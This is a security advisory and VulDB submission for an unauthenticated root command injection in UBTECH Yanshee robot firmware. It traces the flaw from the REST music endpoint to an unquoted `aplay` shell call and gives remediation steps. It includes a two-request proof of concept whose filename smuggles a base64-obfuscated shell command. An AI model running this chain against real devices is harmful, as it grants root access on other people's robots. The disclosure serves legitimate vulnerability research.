# [CVE-TBD] UBTECH Yanshee v2.9.0.53 OS Command Injection in Music Playback

## VulDB Submission Fields

- Vendor: UBTECH
- Product: Yanshee
- Version or Commit: v2.9.0.53 (yanshee_ota_v2.9.0.53_e5b4983f24d1efab22a20a4493afdcbd.tar.gz)
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/ubtech-yanshee/04-music-playback-command-injection
- Description:

```
An OS command injection vulnerability was discovered in UBTECH Yanshee firmware v2.9.0.53. The unauthenticated apollo REST service on TCP port 9090 exposes PUT /v1/media/music, whose JSON "name" field is forwarded unchanged to the voice ROS node (/opt/yanshee/lib/voice/voice, started as root). The node's MusicPlayer resolves the name against /home/pi/Documents/music, checks that the file exists, and then builds the command aplay <path>& and executes it through /bin/sh without quoting the path. A music file whose name contains shell metacharacters passes the existence check and is interpreted by the shell, so playing it executes arbitrary commands as root. The file can be placed without authentication through the sibling upload defect in POST /v1/media/music (YANSHEE-F3), which accepts an arbitrary absolute filename and writes it as root. Reproduction: send the two requests in poc-request.txt; the first writes /home/pi/Documents/music/zz;id>$(echo L29wdC95YW5zaGVlL2xpYi92b2ljZS9mNA==|base64 -d);.mp3, the second starts playback of that name, and /opt/yanshee/lib/voice/f4 then contains uid=0(root) gid=0(root) groups=0(root) while the service answers HTTP 200 {"code":0,"msg":"success"}. An unauthenticated attacker on the same LAN executes arbitrary commands as root. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The Yanshee music-playback path builds a shell command from a request-supplied
filename. The Python API controller forwards the JSON `name` field to the voice
ROS node, which verifies that the file exists and then executes
`aplay <path>&` through `/bin/sh`. The path is not quoted, so a filename that
contains `;`, `$(...)` or a redirection is reinterpreted as shell syntax and
the injected command runs with the privileges of the voice node (root).

### Affected Product and Firmware

- Vendor: UBTECH Robotics
- Product: Yanshee humanoid educational robot (Raspberry Pi Compute Module 3)
- Firmware: v2.9.0.53, published as the NOOBS-style recovery/OTA package
  `yanshee_ota_v2.9.0.53_e5b4983f24d1efab22a20a4493afdcbd.tar.gz`
- Package SHA-256: `16c5cce6c3f10abf8bcd9c045f57b6dfdb1d930a63d264b59a8d8001738298c6`
- Root filesystem: Raspbian Stretch (kernel 4.14), 32-bit ARM (armv7l)
- Vulnerable component: `/opt/yanshee/lib/voice/voice` (class `MusicPlayer`,
  helper `voice_utils_execcmd`), reached through
  `/opt/yanshee/lib/python2.7/dist-packages/apollo/controllers/media_controller.py`,
  function `put_media_music()`
- Service: apollo REST service on TCP 9090, basePath `/v1`, no authentication

### Vulnerability Details and Root Cause

`put_media_music()` forwards the request body to the ROS service without
filtering:

```python
body = MediaMusicOperation.from_dict(connexion.request.get_json())
operation = body.operation
name = body.name
total_time, rc = ros_communicator("voice_music_play")(operation, name, None, user_name, 0)
```

The voice node implements `voice_music_play` in `MusicPlayer`. The binary
contains the command templates:

```
aplay %s&
aplay %s
```

and executes them through its `voice_utils_execcmd()` helper, which uses
`/bin/sh`. The player first checks that the file exists under the music
directory (`/home/pi/Documents/music`), which is why a name that does not
correspond to an existing file is rejected with code 120
(`Cannot found the music file!`). The check does not sanitise the name: a file
whose own name contains metacharacters satisfies it, and the name is then
interpolated into the shell command without quoting.

A file with such a name can be created remotely and without authentication
through the upload defect reported as YANSHEE-F3: `POST /v1/media/music` saves
the multipart filename with `os.path.join()` and `file.save()` and accepts an
absolute path. The two defects are independent - the playback sink is unquoted
regardless of how the file was created - but together they give a fully remote
chain.

### Vulnerable Component / Function / Call Chain

```
PUT /v1/media/music  {"operation":"start","name":"<attacker name>"}
  -> apollo.controllers.media_controller.put_media_music(body)
     -> ros_communicator("voice_music_play")(operation, name, ...)
        -> /opt/yanshee/lib/voice/voice : MusicPlayer
           -> existence check on /home/pi/Documents/music/<name>
           -> voice_utils_execcmd("aplay /home/pi/Documents/music/<name>&")
              -> /bin/sh  ->  injected command runs as root
```

### Authentication Requirements and Attack Conditions

- Authentication: none on either request.
- Access: any host that can reach TCP 9090 on the robot.
- User interaction: none.
- Precondition: a file with the chosen name exists in
  `/home/pi/Documents/music`; the unauthenticated upload endpoint
  (`POST /v1/media/music`, see YANSHEE-F3) creates one in a single request.

### Proof of Concept and Reproduction

`poc-request.txt` contains both raw HTTP requests. Send `[Step 1]` (multipart
upload of a filename containing the payload) and then `[Step 2]` (playback of
that name), for example by feeding each block to the service with `nc`:

```
[Step 1] POST /v1/media/music   filename="/home/pi/Documents/music/zz;id>$(echo L29wdC95YW5zaGVlL2xpYi92b2ljZS9mNA==|base64 -d);.mp3"
[Step 2] PUT  /v1/media/music   {"operation":"start","name":"zz;id>$(echo L29wdC95YW5zaGVlL2xpYi92b2ljZS9mNA==|base64 -d);.mp3"}
```

`L29wdC95YW5zaGVlL2xpYi92b2ljZS9mNA==` is base64 for
`/opt/yanshee/lib/voice/f4`, so the injected `id` output is written to an
absolute path instead of the node's working directory.

Normal-input control: `[Step 2]` with `"name":"song.mp3"` (an ordinary file in
the music directory) returns the same `{"code":0,"msg":"success"}` response and
executes only `aplay /home/pi/Documents/music/song.mp3`.

### Observed Results and Evidence

Both requests answer HTTP 200:

```
{
  "code": 0,
  "data": {"total_time": 0},
  "msg": "success"
}
```

The voice node log shows the shell parsing the injected fragment:

```
sh: 1: .mp3: not found
```

and the injected command's output is written as root:

```
-rw-r--r-- 1 root root 39 /opt/yanshee/lib/voice/f4
uid=0(root) gid=0(root) groups=0(root)
```

The voice node runs as root (`Uid: 0 0 0 0`), like the other nodes started by
the root-owned `/etc/init.d/ubtedu-ros` script.

### Security Impact

An unauthenticated attacker on the same LAN executes arbitrary commands as root
by combining one upload request and one playback request. This is a second,
independent root command-execution path in the same firmware, in a different
component and with a different fix from the `post_motions()` injection
(YANSHEE-F1). It also breaks the separation between the REST front end and the
voice node, which trusts the name it receives.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command
  ('OS Command Injection')
- CVSS 3.1: `AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` (8.8)

### Related CVEs / Novelty Analysis

NVD CVE API searches for `Yanshee`, `UBTECH`, `Ubtech Robotics` and
`yanshee robot` returned no entries, and no advisory or public report describing
the Yanshee voice node was found through GitHub or general web search. The
defect is distinct from the `post_motions()` injection (different endpoint,
different component, different sink: `aplay` in the C++ voice node versus
`unzip` in the Python controller) and from the upload traversal that supplies
the filename (YANSHEE-F3); each needs its own fix.

### Suggested Remediation

- Do not build shell strings from request data. Use an argv-style call
  (`execlp("aplay", "aplay", path, NULL)`) or quote the path with a single
  validated argument.
- Validate the music name against the list of files returned by the music
  directory listing, rejecting names that contain `/`, `;`, `$`, backticks,
  `|`, `>` or whitespace.
- Fix the upload traversal (YANSHEE-F3) so metacharacter filenames cannot be
  created through the API.
- Run the voice node as an unprivileged user.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested (`CVE-TBD`). This directory is the public advisory.
